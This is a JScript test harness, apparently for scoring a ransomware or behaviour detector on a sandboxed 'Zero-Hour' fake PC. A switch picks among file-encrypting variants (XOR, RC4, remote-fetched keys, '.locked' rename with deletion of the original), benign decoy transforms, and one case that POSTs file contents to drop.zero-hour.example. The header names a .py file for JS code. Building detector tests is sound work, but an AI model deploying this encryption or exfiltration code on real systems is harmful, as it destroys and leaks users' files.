// 범인 찾기 채점용 스크립트(score/culprit-js.py). 둘째 줄의 W를 바꾸며 돌린다. 가짜 PC 밖에서는 움직이지 않는다.
var W = 0;
var HOME = 'C:\\Zero-Hour\\', fso = new ActiveXObject('Scripting.FileSystemObject');
function guard() {
  var f = HOME + 'FAKE-PC.txt';
  if (new ActiveXObject('WScript.Network').ComputerName != 'ZERO-HOUR' || !fso.FileExists(f)) return false;
  return fso.OpenTextFile(f).ReadAll() == 'This is the Zero-Hour fake PC. Nothing here is real.';
}
// 바이트를 글자 하나씩으로. x-user-defined는 128부터의 바이트를 U+F780…에 둔다
function load(p) { var s = new ActiveXObject('ADODB.Stream'); s.Type = 2; s.Charset = 'x-user-defined'; s.Open(); s.LoadFromFile(p); var t = s.ReadText(); s.Close(); return t; }
function save(p, t) { var s = new ActiveXObject('ADODB.Stream'); s.Type = 2; s.Charset = 'x-user-defined'; s.Open(); s.WriteText(t); s.SaveToFile(p, 2); s.Close(); }
function chr(b) { return String.fromCharCode(b > 127 ? b | 0xf700 : b); }
function keyOf(n) { var k = []; for (var i = 0; i < n; i++) k.push(Math.floor(Math.random() * 256)); return k; }
var BAKED = [0x5a, 0x91, 0x3c, 0x17, 0xe2, 0xaa, 0x0d, 0x6b], WORD = 'zero-hour practice key';

function mixXor(t, k) { var o = []; for (var i = 0; i < t.length; i++) o.push(chr((t.charCodeAt(i) & 255) ^ k[i % k.length])); return o.join(''); }
var mixAdd = function (t, k) { var o = ''; for (var i = 0; i < t.length; i++) o += chr((t.charCodeAt(i) + k[i % k.length]) & 255); return o; };
function mixRc4(t, k) {
  var s = [], i, j = 0, x, o = [];
  for (i = 0; i < 256; i++) s[i] = i;
  for (i = 0; i < 256; i++) { j = (j + s[i] + k[i % k.length]) & 255; x = s[i]; s[i] = s[j]; s[j] = x; }
  i = j = 0;
  for (var n = 0; n < t.length; n++) { i = (i + 1) & 255; j = (j + s[i]) & 255; x = s[i]; s[i] = s[j]; s[j] = x; o.push(chr((t.charCodeAt(n) & 255) ^ s[(s[i] + s[j]) & 255])); }
  return o.join('');
}
var Box = { mix: function (t, k) { var o = [], n = t.length; while (n--) { var c = t.charCodeAt(n) & 255; c ^= k[n % k.length]; o[n] = chr(c); } return o.join(''); } };
function mixReplace(t, k) { var i = 0; return t.replace(/[\s\S]/g, function (c) { return chr((c.charCodeAt(0) & 255) ^ k[i++ % k.length]); }); }
function codes(s) { var k = []; for (var i = 0; i < s.length; i++) k.push(s.charCodeAt(i)); return k; }
function ask(path) { var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://key.zero-hour.example' + path, false); x.send(); return x.responseText; }
var B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
function base64(t) { var o = []; for (var i = 0; i < t.length; i += 3) { var a = t.charCodeAt(i) & 255, b = t.charCodeAt(i + 1) & 255, c = t.charCodeAt(i + 2) & 255, v = a << 16 | b << 8 | c; o.push(B64.charAt(v >> 18), B64.charAt(v >> 12 & 63), i + 1 < t.length ? B64.charAt(v >> 6 & 63) : '=', i + 2 < t.length ? B64.charAt(v & 63) : '='); } return o.join(''); }
function hex(t) { var o = []; for (var i = 0; i < t.length; i++) { var h = (t.charCodeAt(i) & 255).toString(16); o.push(h.length < 2 ? '0' + h : h); } return o.join(''); }

function work(p) {
  var t, k;
  switch (W) {
    case 0: save(p, mixXor(load(p), KEY)); break;
    case 1: save(p, mixAdd(load(p), KEY)); break;
    case 2: save(p, mixRc4(load(p), KEY)); break;
    case 3: save(p, Box.mix(load(p), KEY)); break;
    case 4: save(p, mixReplace(load(p), KEY)); break;
    case 5: k = new Date().getTime() % 65521; save(p, mixXor(load(p), [k & 255, k >> 8])); break;
    case 6: save(p, mixXor(load(p), BAKED)); break;
    case 7: save(p, mixXor(load(p), codes(WORD))); break;
    case 8: save(p, mixXor(load(p), codes(ask('/key')))); break;
    case 9: eval('function inner(t, k) { var o = []; for (var i = 0; i < t.length; i++) o.push(chr((t.charCodeAt(i) & 255) ^ k[i % k.length])); return o.join(""); } save(p, inner(load(p), KEY));'); break;
    case 10: save(p + '.locked', mixXor(load(p), KEY)); fso.DeleteFile(p); break;
    case 11: t = load(p); save(p, mixXor(t.substr(0, 600), KEY) + t.substr(600)); break;
    case 20: save(p + '.bak', load(p)); break;
    case 21: fso.CopyFile(p, p + '.bak'); break;
    case 22: save(p + '.b64', base64(load(p))); break;
    case 23: save(p + '.hex', hex(load(p))); break;
    case 24: save(p + '.up', load(p).toUpperCase()); break;
    case 25: t = load(p); save(p + '.rev', t.split('').reverse().join('')); break;
    case 26: save(p + '.size', 'size ' + load(p).length); break;
    case 27: t = load(p); save(p + '.list', 'name: ' + p + '\r\n' + t.slice(0, 500)); break;
    case 28: var r = fso.OpenTextFile(p), w = fso.CreateTextFile(p + '.lines', true), n = 0; while (!r.AtEndOfStream) w.WriteLine(++n + ' ' + r.ReadLine()); w.Close(); r.Close(); break;
    case 29: t = load(p); var o = []; for (var i = 0; i < t.length; i++) o.push(chr(255 - (t.charCodeAt(i) & 255))); save(p + '.neg', o.join('')); break;
    case 30: var s = new ActiveXObject('ADODB.Stream'); s.Type = 1; s.Open(); s.LoadFromFile(p); var d = new ActiveXObject('MSXML2.DOMDocument').createElement('b'); d.dataType = 'bin.base64'; d.nodeTypedValue = s.Read(); s.Close(); save(p + '.b64', d.text); break;
    case 31: var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('POST', 'http://drop.zero-hour.example/up', false); x.send(hex(load(p).substr(0, 900))); break;
    case 32: save(p + '.log', new Date().getTime() + ' ' + Math.random() + ' looked at a file'); break;
  }
}
if (guard()) {
  var KEY = W < 20 ? keyOf(16) : null;
  work(HOME + 'Documents\\b.txt');
  work(HOME + 'Photos\\a.bin');
} else WScript.Echo('이 스크립트는 Zero-Hour의 가짜 PC에서만 움직이는 연습용입니다.');
